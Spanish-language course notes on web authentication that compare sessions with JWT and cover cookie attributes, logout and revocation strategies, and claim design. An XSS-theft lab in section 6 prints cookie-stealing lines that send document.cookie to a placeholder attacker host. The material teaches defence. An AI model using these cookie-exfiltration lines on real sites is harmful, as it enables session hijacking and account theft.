# Material de Clase
## Consolidación de Estrategias de Autenticación Modernas

Clase en vivo de cierre del módulo. Proyecto de referencia: `ClaseJWTySessions`
(Express + Mongoose, patrón DAO/Repository/Service/Controller).

---

## 1. Duelo de Arquitecturas: Session-based vs Token-based

### Comparativa técnica

| Criterio | Sesiones (server-side) | JWT (stateless) |
| --- | --- | --- |
| Estado | Se guarda en el servidor (memoria, BD o Redis) | Se guarda en el cliente (payload firmado) |
| Verificación | Lookup en store (lectura de sesión) | Verificar firma (hash) + `exp` |
| Escalado horizontal | Problema: hay que compartir el store (Redis) | Natural: cualquier instancia verifica sin consultar nada |
| Revocación | Inmediata (borrar sesión) | Compleja (blacklist, TTL corto, refresh rotation) |
| Logout | Confiable: se destruye server-side | Stateless: el token sigue válido hasta expirar |
| Exposición CSRF | Alta: cookie es automática → hay que mitigar (SameSite, token CSRF) | Baja si va en `Authorization: Bearer` (no automática) |
| Exposición XSS | La cookie `HttpOnly` queda protegida | Riesgo si se guarda en `localStorage` |
| Payload | Solo un ID de referencia (`sessionId`) | Datos embebidos (claims) → menor latencia en lookup |
| Tamaño de request | Chico | Más grande (header puede crecer) |

### Regla de decisión (quick reference)

- **Sesiones**: cuando necesitás revocación inmediata, cierre de sesión confiable,
  o datos de sesión voluminosos (carritos, datos de usuario). Costo: infraestructura
  de sesión compartida (Redis) al escalar.
- **JWT**: cuando tenés múltiples microservicios / una API que va a consumir
  distintos clientes y querés verificación sin estado. Costo: gestión de ciclo de
  vida del token (revocación, refresh).

### Los tres casos del debate (respuesta sugerida)

| Caso | Recomendación | Por qué |
| --- | --- | --- |
| **Banca** | Sesiones (server-side, cortas) | Requisito de revocación inmediata ante fraude, cierre de sesión en todos los dispositivos, auditabilidad. El costo de escalar con Redis se paga por seguridad. |
| **SaaS** (dashboard web) | Híbrido: sesión corta para la web + refresh token con rotación | Balance entre UX y control; revocación del refresh al hacer logout. |
| **Mobile** (app nativa) | JWT + Refresh Token | No hay cookie que CSRFear, el token viaja en header; el ciclo de vida se controla con refresh corto y revocación selectiva. |

---

## 2. Anatomía de Seguridad de la Cookie

### Atributos avanzados

| Atributo | Qué hace | Valor recomendado |
| --- | --- | --- |
| `HttpOnly` | Bloquea el acceso a `document.cookie` (invisible para JS). Mitiga robo por XSS. | Siempre `HttpOnly` para el access token |
| `Secure` | La cookie solo viaja por HTTPS. Evita robo en tránsito / red local. | Siempre `Secure` (a excepción de localhost en dev) |
| `SameSite` | Controla el envío en requests cross-site. Mitiga CSRF. | `SameSite=Lax` (default moderno) o `Strict`; `None` solo con `Secure` |
| `Domain` / `Path` | Alcance de envío. | Lo más restringido posible (`Path=/`) |
| `Expires` / `Max-Age` | Duración de la cookie. | Máximo corto; si hay refresh, aún más corto |

### Código de referencia (Express)

```js
// Guardar access token en cookie con atributos seguros
res.cookie("access_token", token, {
  httpOnly: true,   // invisible para JS -> mitiga XSS
  secure: true,     // solo HTTPS
  sameSite: "lax",  // mitiga CSRF
  maxAge: 15 * 60 * 1000, // 15 min
});

// Borrar al hacer logout
res.clearCookie("access_token", { httpOnly: true, secure: true, sameSite: "lax" });
```

### ¿Por qué `localStorage` es un riesgo?

`localStorage` es accesible por cualquier JavaScript que corra en el origen.
Un solo XSS convierte un token en "juguete del atacante":

| Almacenamiento | Legible por JS | Robo por XSS | Robo por CSRF |
| --- | --- | --- | --- |
| `localStorage` | Sí | **Alto** (extracción directa) | No aplica |
| Cookie sin `HttpOnly` | Sí | **Alto** (se lee con `document.cookie`) | Medio/alto |
| Cookie con `HttpOnly` + `SameSite=Lax` | No | Bajo (no la ve JS) | Bajo |

Regla práctica: **tokens en cookie `HttpOnly`** (no en localStorage), y enviar el
token en `Authorization` solo cuando el cliente no pueda usar cookies (mobile,
frontend separado) asumiendo el riesgo de XSS con mitigaciones.

---

## 3. El Laberinto del Logout

### Caso 1: Sesiones (server-side)

```js
// Con express-session
req.session.destroy((err) => {
  res.clearCookie("connect.sid");
  return res.status(200).json({ status: "success", message: "Sesión cerrada" });
});
```

- El logout **sí funciona**: se elimina la sesión del store.
- En sistemas distribuidos la sesión debe vivir en un store compartido (Redis),
  no en memoria de cada instancia.

### Caso 2: JWT stateless — el problema

Un JWT firmado sigue siendo válido hasta su `exp`. El servidor no sabe si el
usuario "cerró sesión". Estrategias de mitigación:

| Estrategia | Cómo | Costo |
| --- | --- | --- |
| **TTL corto** | `exp` de 10–15 min | UX (re-login frecuente) si no hay refresh |
| **Blacklist/denylist** | Guardar `jti` (id del token) en Redis hasta que expire | Estado que se reintroduce |
| **Rotación de refresh** | Refresh de 1 uso: se invalida al emitir uno nuevo | Complejidad de concurrencia |
| **Lista blanca de sesiones** | Guardar el `jti` activo; logout lo borra | Tantas consultas como verificación |
| **Cambio de secreto** | Rotar `JWT_SECRET` al logout | Invalida TODOS los tokens (drástico) |

### Recomendación para el proyecto

```js
// 1. Guardar el jti del refresh token
await RefreshTokenModel.create({
  userId: user._id,
  jti: jti,
  expiresAt: ...,
  revoked: false,
});

// 2. Al hacer logout
await RefreshTokenModel.updateOne({ jti }, { revoked: true, revokedAt: new Date() });
```

- El **access token** expira rápido y no hace falta invalidarlo.
- El **refresh token** es revocable: blacklist + rotación.
- El **logout cierra la puerta de entrada** aunque el access token aún respire
  unos minutos.

---

## 4. Taller de Diseño de Claims

### Qué SÍ incluir

- `sub` (subject): ID del usuario. Estándar.
- `iat` (issued at) y `exp` (expiration). Estándares.
- `jti` (JWT ID): identificador único del token → habilitar revocación.
- `role` (rol): para autorización sin consultar la BD.

```js
const token = jwt.sign(
  {
    sub: user._id.toString(),
    role: user.role,
    jti: crypto.randomUUID(),
  },
  process.env.JWT_SECRET,
  { algorithm: "HS256", expiresIn: "15m", issuer: "backend-ii" }
);
```

### Qué NO incluir

- **Nada sensible**: no hay password, email personal, datos bancarios, DNI.
  El payload se puede **decodificar sin secreto** (solo la firma está protegida).
- **Datos que cambian a menudo**: el payload queda "congelado" hasta `exp`.
- **Datos grandes**: cada claim infla el header; hay límites de tamaño.

### Firma digital vs Cifrado (repaso previo)

| | Firma (HS256/RS256) | Cifrado (JWE) |
| --- | --- | --- |
| Objetivo | **Integridad y autenticidad** | Confidencialidad |
| ¿Se puede leer el payload? | Sí (base64) | No |
| Uso típico | JWT de acceso | Intercambio de datos secretos |

Punto clave para la clase: **firmar no es cifrar**. El token se lee en
[jwt.io](https://jwt.io) sin el secreto; la firma solo prueba que no fue
alterado y quién lo emitió.

---

## 5. Actividad 1: Desafío "Check-the-Cookie"

Pasos para identificar la estrategia de sesión de un sitio real:

1. Abrir las DevTools (`F12`) → pestaña **Application** → **Cookies** (Chrome)
   o **Storage → Cookies** (Firefox).
2. Listar las cookies del dominio y registrar:
   - Nombre y dominio (`connect.sid` → sesión; `access_token` / `jwt` → token).
   - ¿Tiene `HttpOnly`? (si no, ¿qué implica?)
   - ¿`Secure`? ¿`SameSite`? ¿`Expires` (session vs persistente)?
3. En la pestaña **Network**, abrir una request y ver los headers
   `Cookie` (envío automático) y `Authorization: Bearer ...` (token en header).
4. En **Application → Local/Session Storage**, buscar tokens guardados en JS.
5. Conclusión por sitio: ¿sesión server-side, JWT en cookie, o JWT en localStorage?

Checklist de respuestas esperadas:

| Señal | Estrategia |
| --- | --- |
| Cookie con `HttpOnly` y sin valor en localStorage | Sesión server-side |
| `Authorization: Bearer <jwt>` en cada request | Token-based |
| Token en localStorage | Token-based con riesgo XSS |
| Cookie de sesión + refresh token | Híbrido |

---

## 6. Actividad 2: Simulación de Ataque

Ver `docs/demo/robo-token.html`. **Requisito:** el demo necesita el servidor
corriendo (la cookie la fija el backend). Levantar con `npm run dev` (o
`node app.js`) y abrir `http://localhost:8080/robo-token.html`. La cookie se
crea vía el endpoint `GET /api/sessions/demo/cookie?httpOnly=0|1`, así que el
atributo `HttpOnly` es real y se verifica en F12 → Application → Cookies
(columna `HttpOnly` con check).

La simulación muestra, en vivo:

1. Un token guardado como **cookie sin `HttpOnly`**.
2. Un "script malicioso" que lo extrae con `document.cookie` y lo
   "exfiltra" (en el demo se muestra el token en pantalla; en la vida real
   se enviaría a `https://atacante.com/steal?token=...`).
3. La misma cookie **con `HttpOnly`**: el script malicioso ya no la ve
   (aunque F12 muestra que el navegador la sigue enviando en cada request).
4. Un payload JWT decodificado (parte de la `Anatomía del payload`).

Secuencia sugerida en clase:

1. Ejecutar el ataque con la cookie sin `HttpOnly` → se roba el token.
2. Activar `HttpOnly` (el servidor re-emite la cookie) → el ataque falla y se
   confirma en F12.
3. Decodificar el payload y discutir el taller de claims (sección 4).
4. Debrief: ¿qué atributos faltaban? ¿qué pasa si el token está en localStorage?

El vector real (solo para explicar, no ejecutar):

```js
// Inyectado por XSS en una página legítima
fetch("https://atacante.com/collect?c=" + document.cookie);
// o
new Image().src = "https://atacante.com/pixel.png?c=" + document.cookie;
```

Mitigación en 3 capas: validar/sanitizar input (prevenir XSS) → `HttpOnly`
(bloquear lectura) → `SameSite` (frenar CSRF).

---

## 7. Actividad 3: Debate Arquitectónico

Metodología: para cada caso, evaluar tres ejes antes de decidir.

1. **Seguridad**: revocación, exposición a XSS/CSRF, requisitos de auditoría.
2. **Escalado**: ¿cuántas instancias? ¿estado compartido? ¿picos de tráfico?
3. **UX / clientes**: web, mobile, terceros; frecuencia de re-login tolerable.

### Caso A: Banca
- Exigencia: revocar acceso al instante (robo, fraude, cambio de dispositivo).
- Conclusión: **sesiones server-side** en Redis, cortas, con logout global.
- El "coste" de infraestructura se justifica por requisito de seguridad.

### Caso B: SaaS (dashboard web multi-tenant)
- Necesita buena UX (no re-login continuo) + logout confiable.
- Conclusión: **híbrido** — access token de 15 min en cookie `HttpOnly` +
  `SameSite=Lax`, refresh token con rotación y revocación.
- El refresh revocable resuelve el "laberinto del logout" del tema 3.

### Caso C: Mobile (app nativa)
- No hay cookie automática; las apps pueden guardar tokens en el keychain.
- Conclusión: **JWT + Refresh Token**, token en header `Authorization`.
- La revocación se maneja con blacklist del refresh + `jti`.

---

## 8. Cheatsheet final

- Token de acceso: cookie `HttpOnly` + `Secure` + `SameSite=Lax`, `exp` corto.
- Refresh token: más largo, 1 uso (rotación), revocable, guardado en BD/Redis.
- Claims: `sub`, `exp`, `iat`, `jti`, `role`. Nada sensible, nada grande.
- Logout JWT = revocar refresh + borrar cookie; el access expira solo.
- Firmar no es cifrar: el payload siempre se puede leer.
- localstorage = regalo para XSS. Cookie sin HttpOnly también.
